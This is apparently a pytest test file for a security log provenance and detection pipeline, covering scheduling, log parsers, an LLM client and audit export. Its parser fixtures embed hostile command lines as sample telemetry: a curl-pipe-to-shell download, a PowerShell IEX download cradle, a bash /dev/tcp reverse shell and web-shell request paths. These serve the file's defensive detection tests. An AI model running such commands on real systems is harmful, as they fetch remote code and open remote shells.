"""v2 盲测稳健性与调度加固专项单元测试（覆盖 21 场景并发调度、Stage 1 容错/新解析器、LLM 客户端与护栏兜底）。"""

from __future__ import annotations

import hashlib
import json
import threading
import time
from pathlib import Path
from typing import Any

import pytest

from submission_agent.provenance.agents.model_client import (
    MockModelBackend,
    ModelClient,
    OpenAICompatibleBackend,
    _extract_json_text,
)
from submission_agent.provenance.audit.deterministic import DeterministicAuditor
from submission_agent.provenance.audit.exporter import StorylineExporter
from submission_agent.provenance.budget import BudgetAllocation, BudgetManager
from submission_agent.provenance.config import (
    FIXED_MODEL_NAME,
    AppConfig,
    BudgetConfig,
    ModelConfig,
    load_config,
)
from submission_agent.provenance.ingestion.reader import infer_format, infer_source
from submission_agent.provenance.models import Prediction, ScenarioContext, ScenarioResult
from submission_agent.provenance.normalization.parsers import parse_record
from submission_agent.provenance.scheduler import _INGEST_SEMAPHORE, run_scenarios
from submission_agent.provenance.storage.builder import _clamp_sqlite_int, build_scenario_db
from submission_agent.provenance.storage.db import (
    create_secondary_indexes,
    init_schema,
    open_writer_connection,
    verify_and_finalize_db,
)
from submission_agent.provenance.storage.repository import ProvenanceRepository
from submission_agent.provenance.storage.run_store import RunStore
from submission_agent.provenance.workflow.nodes import WorkflowRuntime, compute_stage_time_guardrails


class _FakeClock:
    def __init__(self, start: float = 1000.0) -> None:
        self._lock = threading.Lock()
        self.now = start

    def __call__(self) -> float:
        with self._lock:
            return self.now

    def advance(self, seconds: float) -> None:
        with self._lock:
            self.now += seconds


def test_default_yaml_v2_budget_and_parallel_allocation() -> None:
    """验证 default.yaml 保留 20 元/3600 秒硬限并启用 6 路并发、2 路建库、公平波次封顶与 14 活跃图高置信扩展。"""
    cfg = load_config(env={})
    assert cfg.budget.global_hard_cost_cny == pytest.approx(20.0)
    assert cfg.budget.global_soft_cost_cny == pytest.approx(18.0)
    assert cfg.budget.second_pass_fraction == pytest.approx(0.0)
    assert cfg.budget.parallel_scenarios == 6
    assert cfg.budget.ingest_concurrency == 3
    assert cfg.budget.scenario_cost_elastic_factor == pytest.approx(1.8)
    assert cfg.budget.cleanup_build_db is True
    assert cfg.seed.max_context_rounds == 1
    assert cfg.seed.max_active_graphs == 10
    assert cfg.seed.max_concurrency == 3
    assert cfg.trace.max_concurrency == 3
    assert cfg.audit.max_concurrency == 3
    assert cfg.audit.graphs_per_batch == 10
    assert cfg.model.timeout_seconds == pytest.approx(160.0)

    clock = _FakeClock(start=0.0)
    bm = BudgetManager(cfg.budget, cfg.model, clock=clock)
    # 23 场景 5 路并发且已有 4 路在途：计入 0.5*4 在途波次，防止前中段透支尾场景墙钟
    alloc23 = bm.allocate_scenario(
        "B10",
        remaining_scenarios=14,
        pass_index=1,
        parallel_slots=5,
        cost_remaining_scenarios=18,
        active_parallel=4,
        total_scenarios=23,
    )
    # eff_work = 14 + 2 = 16, eff_slots = 5, waves = 3.2 -> 3450 / 3.2 = 1078, capped by max_scenario_wall_seconds (720)
    assert alloc23.wall_limit_seconds == pytest.approx(720.0)
    assert alloc23.cost_limit_cny == pytest.approx(18.0 / 18.0 * 1.8, abs=1e-6)

    # 验证 23 场景 4 路并发时的动态公平封顶（3450 * 4 / 23 * 1.08 = 648.0 < 720）
    alloc23_p4 = bm.allocate_scenario(
        "B10",
        remaining_scenarios=14,
        pass_index=1,
        parallel_slots=4,
        cost_remaining_scenarios=18,
        active_parallel=3,
        total_scenarios=23,
    )
    assert alloc23_p4.wall_limit_seconds == pytest.approx(3450.0 * 4.0 / 23.0 * 1.08, abs=0.2)


def test_pass2_preserves_audited_nonempty_pass1_even_on_trace_time_guardrail(tmp_path: Path) -> None:
    """验证补丁 1：Pass-1 已完成独立 Audit 且产出非空预测时，即使因 TRACE_TIME_GUARDRAIL 结束，Pass-2 也不重建库或覆写。"""
    from submission_agent.provenance.scheduler import default_analyze_scenario

    sc_dir = tmp_path / "data" / "A1"
    (sc_dir / "data").mkdir(parents=True)
    idx_path = sc_dir / "Label_Index.json"
    idx_path.write_text(
        json.dumps({"pr-a1-1": {"filepath": "data/ecar.json", "linenumber": 1}}),
        encoding="utf-8",
    )
    work_dir = tmp_path / "work" / "A1"
    wf_dir = work_dir / "workflow"
    wf_dir.mkdir(parents=True)
    # 模拟 Pass-1 已完成独立 Audit（stop_reason=TRACE_TIME_GUARDRAIL）且 build/ 已被清理
    (wf_dir / "audit.json").write_text(
        json.dumps({"skipped_model": False, "model_calls": 2, "stop_reason": "TRACE_TIME_GUARDRAIL"}),
        encoding="utf-8",
    )
    (wf_dir / "predict.json").write_text(
        json.dumps({"ta_physical_ids": {"TA0002": ["pr-a1-1"]}, "physical_id_set": ["pr-a1-1"]}),
        encoding="utf-8",
    )

    cfg = load_config(env={})
    bm = BudgetManager(cfg.budget, cfg.model)
    backend = MockModelBackend()
    client = ModelClient.from_env(cfg.model, bm, mock_backend=backend)
    ctx = ScenarioContext(
        name="A1",
        index_path=idx_path,
        data_dir=sc_dir / "data",
        work_dir=work_dir,
        answer_path=tmp_path / "ans" / "A1" / "predict.json",
        run_id="p2-guard",
        config=cfg,
        budget=bm,
        model_client=client,
    )
    alloc = bm.allocate_scenario("A1", remaining_scenarios=1, pass_index=2, parallel_slots=1)
    res = default_analyze_scenario(ctx, alloc, pass_index=2)
    assert res.stop_reason == "PASS1_AUDITED_PRESERVED"
    assert res.prediction.physical_id_set == ["pr-a1-1"]
    assert len(backend.calls) == 0
    assert not (work_dir / "build").exists()


def test_parallel_scheduler_ingest_semaphore_and_build_cleanup(tmp_path: Path) -> None:
    """验证 3 路并发调度器、ingest 信号量严格串行（max=1）以及完结后自动删除 build/ 临时库。"""
    cfg = AppConfig(
        budget=BudgetConfig(
            parallel_scenarios=3,
            ingest_concurrency=1,
            cleanup_build_db=True,
            second_pass_fraction=0.0,
        )
    )
    bm = BudgetManager(cfg.budget, cfg.model)
    client = ModelClient.from_env(cfg.model, bm, mock_backend=MockModelBackend())

    contexts: list[ScenarioContext] = []
    for i in range(6):
        name = f"sc_{i:02d}"
        sc_dir = tmp_path / "data" / name
        (sc_dir / "data").mkdir(parents=True)
        (sc_dir / "data" / "ecar.json").write_text('{"id":"1"}\n', encoding="utf-8")
        idx_path = sc_dir / "Label_Index.json"
        idx_path.write_text(
            json.dumps({f"pr-{name}-1": {"filepath": "data/ecar.json", "linenumber": 1}}),
            encoding="utf-8",
        )
        contexts.append(
            ScenarioContext(
                name=name,
                index_path=idx_path,
                data_dir=sc_dir / "data",
                work_dir=tmp_path / "work" / name,
                answer_path=tmp_path / "ans" / name / "predict.json",
                run_id="par-test",
                config=cfg,
                budget=bm,
                model_client=client,
            )
        )

    lock = threading.Lock()
    state = {"active_total": 0, "peak_total": 0, "active_ingest": 0, "peak_ingest": 0}

    def fake_analyzer(ctx: ScenarioContext, alloc: BudgetAllocation, pass_idx: int) -> ScenarioResult:
        sem = _INGEST_SEMAPHORE.get()
        assert sem is not None
        with lock:
            state["active_total"] += 1
            state["peak_total"] = max(state["peak_total"], state["active_total"])
        try:
            # 模拟 ingest 阶段受信号量保护且产生 build/provenance.sqlite
            with sem:
                with lock:
                    state["active_ingest"] += 1
                    state["peak_ingest"] = max(state["peak_ingest"], state["active_ingest"])
                try:
                    build_dir = ctx.work_dir / "build"
                    build_dir.mkdir(parents=True, exist_ok=True)
                    (build_dir / "provenance.sqlite").write_bytes(b"dummy-db")
                    time.sleep(0.03)
                finally:
                    with lock:
                        state["active_ingest"] -= 1
            # 模拟并发 LLM I/O 阶段
            time.sleep(0.05)
            return ScenarioResult(
                scenario=ctx.name,
                prediction=Prediction(
                    ta_physical_ids={"TA0002": [f"pr-{ctx.name}-1"]},
                    physical_id_set=[f"pr-{ctx.name}-1"],
                ),
                model=FIXED_MODEL_NAME,
                status="COMPLETE",
                stop_reason="COMPLETE",
                stage_seconds={"ingest": 0.03, "seed": 0.02, "trace": 0.02, "audit": 0.01},
            )
        finally:
            with lock:
                state["active_total"] -= 1

    rc, results = run_scenarios(contexts, analyzer=fake_analyzer)
    assert rc == 0
    assert len(results) == 6
    assert state["peak_total"] >= 2
    assert state["peak_ingest"] == 1
    for ctx in contexts:
        assert not (ctx.work_dir / "build").exists()


def test_stage1_non_strict_xml_bare_bash_history_partial_index_and_int64_clamp(tmp_path: Path) -> None:
    """验证无根/畸形 XML 正则回退、裸 .bash_history 解析、越界索引行容忍与 SQLite int64 截断保护。"""
    assert _clamp_sqlite_int(42) == 42
    assert _clamp_sqlite_int(True) is None
    assert _clamp_sqlite_int(1 << 80) is None
    assert _clamp_sqlite_int(-(1 << 80)) is None

    assert infer_source("data/host1/.bash_history") == "BASH_HISTORY"
    assert infer_format("data/host1/.bash_history") == "bash_history"
    assert infer_source("data/host1/audit.log") == "AUDITD"
    assert infer_source("data/host1/eve.json") == "SURICATA"
    assert infer_source("data/host1/squid/access.log") == "SQUID"
    assert infer_source("data/host1/wazuh_alerts.json") == "WAZUH"

    sc_dir = tmp_path / "blind_malformed"
    (sc_dir / "data" / "win1").mkdir(parents=True)
    (sc_dir / "data" / "lin1").mkdir(parents=True)

    # 含非法控制字符且无外层 <Events> 根标签的 Windows Event XML
    xml_text = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>1</EventID>"
        '<TimeCreated SystemTime="2026-01-01T00:00:01Z"/>'
        "<Computer>WIN1</Computer></System>"
        '<EventData><Data Name="Image">C:\\Temp\\bad.exe</Data>'
        '<Data Name="CommandLine">bad.exe \x0b --run</Data>'
        '<Data Name="ProcessId">1234</Data><Data Name="ParentProcessId">400</Data>'
        '<Data Name="ParentImage">C:\\Windows\\System32\\cmd.exe</Data></EventData></Event>\n'
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>1</EventID>"
        '<TimeCreated SystemTime="2026-01-01T00:00:02Z"/>'
        "<Computer>WIN1</Computer></System>"
        '<EventData><Data Name="Image">C:\\Temp\\bad2.exe</Data>'
        '<Data Name="CommandLine">bad2.exe & unescaped</Data>'
        '<Data Name="ProcessId">1235</Data><Data Name="ParentProcessId">1234</Data></EventData></Event>\n'
    )
    (sc_dir / "data" / "win1" / "sysmon.xml").write_text(xml_text, encoding="utf-8")
    (sc_dir / "data" / "lin1" / ".bash_history").write_text(
        "#1745000001\ncurl -s http://198.51.100.1/p.sh | sh\n",
        encoding="utf-8",
    )

    index = {
        "pr-xml-1": {"filepath": "data/win1/sysmon.xml", "linenumber": 1},
        "pr-xml-2": {"filepath": "data/win1/sysmon.xml", "linenumber": 2},
        "pr-bash-1": {"filepath": "data/lin1/.bash_history", "linenumber": 1},
        # 故意注入 1 条越界行号，验证 allow_partial_index=True 不导致整场景崩盘
        "pr-oob-99": {"filepath": "data/lin1/.bash_history", "linenumber": 99},
    }
    (sc_dir / "Label_Index.json").write_text(json.dumps(index), encoding="utf-8")

    work_dir = tmp_path / "build_out"
    report = build_scenario_db(
        sc_dir,
        work_dir,
        enable_fts5=False,
        run_benchmark=False,
        strict_xml=False,
        allow_partial_index=True,
    )
    assert report.status == "PUBLISHED"
    assert report.bound_count == 3
    assert report.retained_physical_ids == 3
    assert report.missing_ids_count == 1


def test_b_list_new_parsers_auditd_suricata_squid_wazuh_syslog() -> None:
    """验证 B 榜新增文本/JSONL 解析器能产出合理实体与关系边。"""
    from submission_agent.provenance.ingestion.reader import RawRecord

    audit_rec = RawRecord(
        filepath="data/lin1/audit.log",
        record_index=1,
        source="AUDITD",
        physical_ids=("pr-a1",),
        raw_text='type=EXECVE msg=audit(1745000010.123:42): argc=2 a0="/bin/sh" a1="-c" exe="/bin/sh" pid=2222 ppid=1111 uid=0',
    )
    c_audit = parse_record(audit_rec)
    assert c_audit and c_audit[0].relation == "EXEC_COMMAND_OBSERVED"
    assert "/bin/sh -c" in str(c_audit[0].attributes.get("command_line"))

    suri_rec = RawRecord(
        filepath="data/sensor/eve.json",
        record_index=1,
        source="SURICATA",
        physical_ids=("pr-s1",),
        raw_text=json.dumps(
            {
                "timestamp": "2026-01-01T00:00:05.000000+0000",
                "event_type": "alert",
                "src_ip": "10.0.0.5",
                "src_port": 51234,
                "dest_ip": "198.51.100.8",
                "dest_port": 443,
                "proto": "TCP",
                "alert": {"signature": "ET TROJAN CobaltStrike Beacon", "severity": 1},
            }
        ),
    )
    c_suri = parse_record(suri_rec)
    assert c_suri and c_suri[0].relation == "ALERT_EVENT"
    assert "CobaltStrike" in str(c_suri[0].attributes.get("signature"))

    squid_rec = RawRecord(
        filepath="data/proxy/squid_access.log",
        record_index=1,
        source="SQUID",
        physical_ids=("pr-q1",),
        raw_text="1745000020.500 120 10.0.0.5 TCP_MISS/200 4096 POST http://198.51.100.9/upload - DIRECT/198.51.100.9 text/plain",
    )
    c_squid = parse_record(squid_rec)
    assert c_squid and c_squid[0].relation == "HTTP_REQUEST_OBSERVED"
    assert c_squid[0].attributes.get("method") == "POST"

    wazuh_rec = RawRecord(
        filepath="data/siem/wazuh.json",
        record_index=1,
        source="WAZUH",
        physical_ids=("pr-w1",),
        raw_text=json.dumps(
            {
                "timestamp": "2026-01-01T00:00:30.000+0000",
                "agent": {"name": "web-01"},
                "rule": {"id": "5715", "level": 10, "description": "SSHD authentication success"},
                "data": {"srcip": "10.0.0.99", "dstuser": "root"},
            }
        ),
    )
    c_wazuh = parse_record(wazuh_rec)
    assert c_wazuh and c_wazuh[0].host_key == "web-01"

    sys_rec = RawRecord(
        filepath="data/lin1/auth.log",
        record_index=1,
        source="SYSLOG",
        physical_ids=("pr-y1",),
        raw_text="May 12 08:15:01 web-01 sshd[3311]: Accepted publickey for root from 10.0.0.99 port 55210 ssh2",
    )
    c_sys = parse_record(sys_rec)
    assert c_sys and c_sys[0].relation == "LOGIN"


def test_model_client_json_extraction_400_downgrade_and_long_timeout_guard() -> None:
    """验证 <think>/说明文字剥离、截断外层不误拆内层、400 JSON mode 自动降级及长超时防雪崩。"""
    # 1) <think> + 前后说明
    raw1 = '<think>internal reasoning {"x": 1}</think>\n结果如下：\n{"verdict": "BENIGN", "score": 1}\n完毕'
    assert json.loads(_extract_json_text(raw1)) == {"verdict": "BENIGN", "score": 1}

    # 2) 截断外层 JSON：不能误提取内层字典
    trunc = '{"decisions": [{"edge_id": 1, "verdict": "BENIGN"}, {"edge_id": 2'
    with pytest.raises(json.JSONDecodeError):
        json.loads(_extract_json_text(trunc))

    # 3) OpenAICompatibleBackend 遇 HTTP 400 response_format 自动降级并缓存
    backend = OpenAICompatibleBackend(base_url="http://127.0.0.1:9999/v1", api_key="sk-test")
    calls_seen: list[dict[str, Any]] = []

    class _Fake400(RuntimeError):
        status_code = 400

    class _FakeResp:
        choices = [
            type(
                "_C",
                (),
                {
                    "finish_reason": "stop",
                    "message": type("_M", (), {"content": '{"ok": true}'})(),
                },
            )()
        ]
        usage = type("_U", (), {"prompt_tokens": 10, "completion_tokens": 5, "completion_tokens_details": None})()

    def _fake_create(**kwargs: Any) -> Any:
        calls_seen.append(dict(kwargs))
        if "response_format" in kwargs:
            raise _Fake400("response_format json_object is unsupported")
        return _FakeResp()

    backend._client = type(
        "_Client",
        (),
        {"chat": type("_Chat", (), {"completions": type("_Comp", (), {"create": staticmethod(_fake_create)})()})()},
    )()
    r1 = backend.complete(
        model="glm-5.3-flash",
        messages=[{"role": "user", "content": "hi"}],
        max_tokens=None,
        reasoning_effort="low",
        temperature=0.0,
        timeout_seconds=30.0,
    )
    assert json.loads(r1.content) == {"ok": True}
    assert len(calls_seen) == 2
    assert "response_format" in calls_seen[0]
    assert "response_format" not in calls_seen[1]
    # 第二次调用直接跳过 response_format
    backend.complete(
        model="glm-5.3-flash",
        messages=[{"role": "user", "content": "hi2"}],
        max_tokens=None,
        reasoning_effort="low",
        temperature=0.0,
        timeout_seconds=30.0,
    )
    assert len(calls_seen) == 3
    assert "response_format" not in calls_seen[2]

    # 4) 长超时防雪崩：单次读超时已等待 >= 60s 且剩余时间不足 1.15x 时不再盲目重试
    clock = _FakeClock(start=100.0)
    cfg = AppConfig(model=ModelConfig(timeout_seconds=90.0, retries=2, backoff_base_seconds=0.0))
    bm = BudgetManager(cfg.budget, cfg.model, clock=clock)
    attempts = {"n": 0}

    def slow_timeout_handler(msgs: list[dict[str, str]], mt: int | None, eff: str) -> str:
        attempts["n"] += 1
        clock.advance(80.0)
        raise TimeoutError("Read timed out after 80s")

    client = ModelClient.from_env(
        cfg.model,
        bm,
        mock_backend=MockModelBackend(slow_timeout_handler),
        clock_fn=clock,
    )
    resp = client.complete_json(
        scenario="S-TIMEOUT",
        messages=[{"role": "user", "content": "slow"}],
        scenario_deadline=clock() + 140.0,
    )
    assert resp.ok is False
    assert attempts["n"] == 1  # 未盲目重发第 2 次


def test_tight_window_trace_not_skipped_and_degraded_audit_fallback(tmp_path: Path) -> None:
    """验证紧窗口下首波 Seed 后必保留 Trace 空间，且 Audit 超时兜底仅在降级时触发。"""
    bcfg = BudgetConfig(
        seed_time_fraction=0.25,
        trace_time_fraction=0.45,
        audit_time_fraction=0.30,
        min_audit_reserve_seconds=95.0,
        max_audit_reserve_fraction=0.38,
        min_call_headroom_seconds=18.0,
    )
    # 模拟紧窗口 total_avail = 70s（曾触发 0.18 < 0.20 数学跳过 Trace Bug）
    g70 = compute_stage_time_guardrails(1000.0, 1070.0, bcfg)
    rt_dummy = WorkflowRuntime.__new__(WorkflowRuntime)
    rt_dummy.guardrails = g70
    rt_dummy.scenario_deadline = 1070.0
    first_wave_dl = rt_dummy.effective_seed_deadline(0, is_first_wave=True)
    assert first_wave_dl is not None
    # 首波 Seed 截止后，距离 trace_deadline 必须严格大于 trace_headroom_seconds，确保 Trace 不会 0 步跳过
    assert (g70.trace_deadline - first_wave_dl) > g70.trace_headroom_seconds + 1.0

    # 构造极简事实库验证 Audit 超时兜底（allow_degraded_seed_fallback=True vs False）
    fact_db = tmp_path / "fact.sqlite"
    run_db = tmp_path / "run.sqlite"
    conn = open_writer_connection(fact_db)
    init_schema(conn, enable_fts5=False)
    conn.executemany(
        "INSERT INTO meta(key, value) VALUES (?, ?);",
        [("scenario_id", "SC-FB"), ("build_id", "b-fb"), ("fts5_enabled", "false")],
    )
    ts = 1_745_000_000_000_000
    conn.execute("INSERT INTO entities VALUES (1,'HOST','host:h1','h1',NULL,NULL,NULL,'{}');")
    conn.execute("INSERT INTO entities VALUES (2,'PROCESS','proc:1:10','/bin/sh',1,?,?,?);", (ts, ts, "{}"))
    conn.execute("INSERT INTO entities VALUES (3,'PROCESS','proc:1:20','/tmp/evil.bin',1,?,?,?);", (ts, ts, "{}"))
    raw_txt = '{"cmd":"/tmp/evil.bin"}'
    raw_hash = hashlib.sha256(raw_txt.encode("utf-8")).hexdigest()
    conn.execute(
        "INSERT INTO raw_evidence VALUES ('pr-fb-1','data/h1/ecar.json',1,'ECAR','h1',?,?,?,'OK',NULL);",
        (ts, raw_txt, raw_hash),
    )
    conn.execute(
        "INSERT INTO edges VALUES (101,'SPAWN',2,3,?,?,?,?,1000,1,NULL,NULL,NULL,'success','RESOLVED',?);",
        (ts, ts, ts, ts, json.dumps({"command_line": "/tmp/evil.bin"})),
    )
    conn.execute("INSERT INTO edge_evidence VALUES (101,'pr-fb-1','DIRECT','EXACT','{}');")
    create_secondary_indexes(conn)
    ok, errs = verify_and_finalize_db(conn)
    assert ok, errs
    conn.close()

    with ProvenanceRepository(fact_db) as repo, RunStore(run_db) as store:
        store.init_run(
            run_id="r-fb",
            scenario_id="SC-FB",
            build_id="b-fb",
            feature_version="v3",
            config_hash="cfg",
        )
        store.commit_seed_decision(
            run_id="r-fb",
            edge_id=101,
            verdict="SUSPICIOUS",
            confidence="HIGH",
            priority=95.0,
            reason="高稀有度可写目录载荷",
            hypothesis="可疑载荷执行",
            questions=["check child"],
            support_edge_ids=[],
            detection_basis={},
            model=FIXED_MODEL_NAME,
            prompt_version="seed-v5",
            create_trace_tasks=True,
        )
        det = DeterministicAuditor(repo, store, run_id="r-fb", valid_physical_ids={"pr-fb-1"}).audit(
            audit_round=1, persist=False
        )
        exp = StorylineExporter(repo, store, run_id="r-fb", valid_physical_ids={"pr-fb-1"})

        # 正常 Audit 路径（非降级）：未证实 DEFER 种子不得泄露导出
        normal_bundle = exp.build_export_bundle(
            det_report=det,
            allow_degraded_seed_fallback=False,
            persist_selected=False,
        )
        assert normal_bundle.prediction.physical_id_set == []

        # Audit 超时/跳过降级路径：高置信单主机 SUSPICIOUS 种子安全兜底导出非空合法预测
        degraded_bundle = exp.build_export_bundle(
            det_report=det,
            allow_degraded_seed_fallback=True,
            persist_selected=False,
        )
        assert degraded_bundle.prediction.physical_id_set == ["pr-fb-1"]


def test_v4_extended_parsers_rules_and_single_step_audit_export(tmp_path: Path) -> None:
    """验证 v4 扩展解析器（Windows 全通道/UserData/Sysmon/Security、扩展 Zeek、CEF/KV/ECS/eCAR）、新规则集及单跳审计采纳导出。"""
    from submission_agent.provenance.detection.engine import load_ruleset
    from submission_agent.provenance.ingestion.reader import RawRecord

    # 1. rules_v2.yaml 完整加载与静态校验（含 9 条 B 榜新规则）
    rs = load_ruleset()
    rule_ids = {r.id for r in rs.rules}
    assert {
        "ids_or_siem_high_alert",
        "persist_service_or_schtask_created",
        "defense_log_cleared_or_impaired",
        "exec_powershell_scriptblock_or_impact_cmd",
        "lateral_named_pipe_suspicious",
        "lateral_admin_share_access",
        "auth_privileged_account_or_group_change",
        "lateral_dcerpc_or_ftp_transfer",
        "file_timestomping_or_ads",
    }.issubset(rule_ids)

    # 2. Windows System 7045 / PowerShell 4104 / Security 1102 (<UserData>) / Sysmon 17 Pipe
    ps_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>4104</EventID><Channel>Microsoft-Windows-PowerShell/Operational</Channel>"
        '<TimeCreated SystemTime="2026-01-01T00:00:01Z"/><Computer>WS01</Computer></System>'
        '<EventData><Data Name="ScriptBlockText">IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.2/a.ps1")</Data></EventData></Event>'
    )
    c_ps = parse_record(RawRecord("data/ws01/powershell.xml", 1, ("pr-ps1",), "WINDOWS_XML", ps_xml))
    assert c_ps and c_ps[0].relation == "EXEC_COMMAND_OBSERVED"
    assert "DownloadString" in str(c_ps[0].attributes.get("command_line"))

    clr_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>1102</EventID><Channel>Security</Channel>"
        '<TimeCreated SystemTime="2026-01-01T00:00:02Z"/><Computer>WS01</Computer></System>'
        "<UserData><LogFileCleared><SubjectUserName>eviladmin</SubjectUserName></LogFileCleared></UserData></Event>"
    )
    c_clr = parse_record(RawRecord("data/ws01/security.xml", 1, ("pr-clr1",), "WINDOWS_SECURITY", clr_xml))
    assert c_clr and c_clr[0].relation == "LOG_CLEARED"
    assert c_clr[0].attributes.get("username") == "eviladmin"

    svc_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>7045</EventID><Channel>System</Channel>"
        '<TimeCreated SystemTime="2026-01-01T00:00:03Z"/><Computer>WS02</Computer></System>'
        '<EventData><Data Name="ServiceName">PSEXESVC</Data><Data Name="ImagePath">C:\\Windows\\PSEXESVC.exe</Data></EventData></Event>'
    )
    c_svc = parse_record(RawRecord("data/ws02/system.xml", 1, ("pr-svc1",), "WINDOWS_XML", svc_xml))
    assert c_svc and c_svc[0].relation == "CREATE_SERVICE"
    assert c_svc[0].attributes.get("service_name") == "PSEXESVC"

    pipe_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>17</EventID><Channel>Microsoft-Windows-Sysmon/Operational</Channel>"
        '<TimeCreated SystemTime="2026-01-01T00:00:04Z"/><Computer>WS02</Computer></System>'
        '<EventData><Data Name="PipeName">\\msagent_42a1</Data><Data Name="Image">C:\\Temp\\beacon.exe</Data><Data Name="ProcessId">888</Data></EventData></Event>'
    )
    c_pipe = parse_record(RawRecord("data/ws02/sysmon.xml", 1, ("pr-pipe1",), "WINDOWS_SYSMON", pipe_xml))
    assert c_pipe and c_pipe[0].relation == "PIPE_EVENT"

    # 3. 扩展 Zeek (kerberos / dce_rpc / notice) 与通用文本 (CEF / iptables / JSON-in-log / ECS JSONL)
    assert infer_source("data/zeek/kerberos.json") == "ZEEK_KERBEROS"
    assert infer_source("data/zeek/dce_rpc.json") == "ZEEK_DCE_RPC"
    assert infer_source("data/zeek/notice.json") == "ZEEK_NOTICE"
    c_krb = parse_record(
        RawRecord(
            "data/zeek/kerberos.json",
            1,
            ("pr-krb1",),
            "ZEEK_KERBEROS",
            json.dumps({"ts": 1745000010.0, "uid": "C123", "id.orig_h": "10.0.0.5", "id.resp_h": "10.0.0.10", "request_type": "TGS", "service": "cifs/FS-01", "success": True}),
        )
    )
    assert c_krb and c_krb[0].relation == "SERVICE_TICKET"

    c_cef = parse_record(
        RawRecord(
            "data/fw/perimeter.log",
            1,
            ("pr-cef1",),
            "TEXT_LOG",
            "2026-01-01T00:01:00Z fw01 CEF:0|Vendor|IDS|1.0|100|ET TROJAN Beacon|8|src=10.0.0.5 dst=198.51.100.7 spt=49152 dpt=443 act=alert",
        )
    )
    assert c_cef and c_cef[0].relation == "ALERT_EVENT"
    assert c_cef[0].attributes.get("dst_ip") == "198.51.100.7"

    c_ecs = parse_record(
        RawRecord(
            "data/edr/custom_events.log",
            1,
            ("pr-ecs1",),
            "TEXT_LOG",
            json.dumps({"@timestamp": "2026-01-01T00:02:00Z", "host": {"name": "srv-9"}, "process": {"executable": "/bin/bash", "command_line": "bash -i >& /dev/tcp/198.51.100.9/4444 0>&1"}}),
        )
    )
    assert c_ecs and c_ecs[0].relation == "SPAWN" and c_ecs[0].host_key == "srv-9"

    # 3b. 官方规范扩展变体：现代 rsyslog ISO-8601、Apache vhost_combined、IIS W3C、Zeek 原生 TSV .log
    c_iso_sys = parse_record(
        RawRecord(
            "data/app-01/auth.log",
            1,
            ("pr-iso1",),
            "SYSLOG",
            "2026-01-01T00:03:00.123456+00:00 app-01 sshd[4102]: Accepted publickey for ops from 198.51.100.15 port 51234 ssh2",
        )
    )
    assert c_iso_sys and c_iso_sys[0].relation == "LOGIN" and c_iso_sys[0].observed_us is not None

    c_vhost = parse_record(
        RawRecord(
            "data/web-01/apache_access.log",
            1,
            ("pr-vh1",),
            "WEB_ACCESS",
            'portal.corp.local:443 198.51.100.22 - - [01/Jan/2026:00:04:00 +0000] "POST /upload/shell.jsp HTTP/1.1" 200 412 "-" "curl/8.4.0"',
        )
    )
    assert c_vhost and c_vhost[0].relation == "HTTP_REQUEST_OBSERVED"
    assert c_vhost[0].attributes.get("client_ip") == "198.51.100.22"
    assert c_vhost[0].attributes.get("uri") == "/upload/shell.jsp"

    c_iis = parse_record(
        RawRecord(
            "data/web-02/u_ex260101.log",
            2,
            ("pr-iis1",),
            "WEB_ACCESS",
            "2026-01-01 00:05:00 10.0.0.20 POST /owa/auth/x.aspx cmd=whoami 443 - 198.51.100.33 Mozilla/5.0 - 200 0 0 12",
        )
    )
    assert c_iis and c_iis[0].relation == "HTTP_REQUEST_OBSERVED"
    assert c_iis[0].attributes.get("uri") == "/owa/auth/x.aspx?cmd=whoami"

    zeek_tsv = tmp_path / "conn.log"
    zeek_tsv.write_text(
        "#separator \\x09\n"
        "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tconn_state\n"
        "#types\ttime\tstring\taddr\tport\taddr\tport\tenum\tstring\n"
        "1745000020.5\tCtsv1\t10.0.0.5\t49999\t198.51.100.44\t443\ttcp\tSF\n",
        encoding="utf-8",
    )
    from submission_agent.provenance.normalization.parsers import iter_parsed_file_records

    tsv_rows = list(iter_parsed_file_records("data/zeek/conn.log", zeek_tsv, {4: ("pr-ztsv1",)}))
    assert len(tsv_rows) == 4
    assert tsv_rows[0][1] == [] and tsv_rows[1][1] == [] and tsv_rows[2][1] == []
    assert tsv_rows[3][1] and tsv_rows[3][1][0].relation == "NETWORK_CONNECT"
    assert tsv_rows[3][1][0].physical_ids == ["pr-ztsv1"]

    # 4. 单跳无因果攻击边被 Audit attack_steps 显式采纳时，exporter 不应静默丢弃
    fact_db = tmp_path / "single_fact.sqlite"
    run_db = tmp_path / "single_run.sqlite"
    conn = open_writer_connection(fact_db)
    init_schema(conn, enable_fts5=False)
    conn.executemany(
        "INSERT INTO meta(key, value) VALUES (?, ?);",
        [("scenario_id", "SC-SINGLE"), ("build_id", "b-s"), ("fts5_enabled", "false")],
    )
    ts = 1_745_000_000_000_000
    conn.execute("INSERT INTO entities VALUES (1,'HOST','host:h1','h1',NULL,NULL,NULL,'{}');")
    conn.execute("INSERT INTO entities VALUES (2,'EVENT','ev:1','svc',1,?,?,?);", (ts, ts, "{}"))
    raw_txt = '{"svc":"PSEXESVC"}'
    raw_hash = hashlib.sha256(raw_txt.encode("utf-8")).hexdigest()
    conn.execute(
        "INSERT INTO raw_evidence VALUES ('pr-s1','data/h1/system.xml',1,'WINDOWS_SYSTEM','h1',?,?,?,'OK',NULL);",
        (ts, raw_txt, raw_hash),
    )
    conn.execute(
        "INSERT INTO edges VALUES (201,'CREATE_SERVICE',1,2,?,?,?,?,1000,1,NULL,NULL,NULL,'success','RESOLVED',?);",
        (ts, ts, ts, ts, json.dumps({"service_name": "PSEXESVC"})),
    )
    conn.execute("INSERT INTO edge_evidence VALUES (201,'pr-s1','DIRECT','EXACT','{}');")
    create_secondary_indexes(conn)
    ok, errs = verify_and_finalize_db(conn)
    assert ok, errs
    conn.close()

    with ProvenanceRepository(fact_db) as repo, RunStore(run_db) as store:
